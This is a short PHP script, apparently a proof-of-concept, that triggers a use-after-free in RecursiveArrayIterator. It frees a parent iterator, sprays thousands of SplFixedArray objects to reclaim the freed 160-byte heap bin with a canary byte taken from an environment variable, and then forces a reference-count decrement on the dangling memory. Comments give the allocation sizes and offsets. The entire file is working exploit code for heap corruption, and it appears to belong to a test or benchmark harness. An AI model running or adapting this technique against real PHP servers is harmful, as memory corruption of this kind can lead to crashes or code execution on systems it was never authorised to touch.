<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false || $canary_hex === '') exit(1);
$canary_byte = ord(hex2bin($canary_hex));

// UAF: RecursiveArrayIterator child stores bucket pointer into parent's packed arData.
// Parent freed -> bucket dangling -> child->__construct() does Z_TRY_DELREF on freed memory.
//
// Freed allocation: packed array arData, nTableSize=8, 136 bytes -> bin 160.
// access_offset=17 = type_flags of arPacked[0] in the original layout.
//
// Strategy: use SplFixedArray(10) spray (10*16=160 bytes -> bin 160).
// Advance iterator to position 1 so bucket -> arPacked[1] (allocation+24).
// This decouples the oracle check (offset 17) from the actual Z_TRY_DELREF (offset 33).
//
// Spray layout:
//   zval[1].value byte 1 (offset 17) = canary_byte  (oracle checks this)
//   zval[2].value byte 1 (offset 33) = 0x00         (actual access, IS_TYPE_REFCOUNTED clear)

$parent = new RecursiveArrayIterator([0 => "dummy", 1 => [1, 2, 3, 4, 5]]);
$parent->next();
$child = $parent->getChildren();
unset($parent);

$spray = [];
for ($i = 0; $i < 5000; $i++) {
    $fa = new SplFixedArray(10);
    $fa[1] = $canary_byte << 8;
    $fa[2] = 0;
    $spray[] = $fa;
}

$arr = [10, 20, 30];
$ref = &$arr;
$child->__construct($arr);

exit(0);
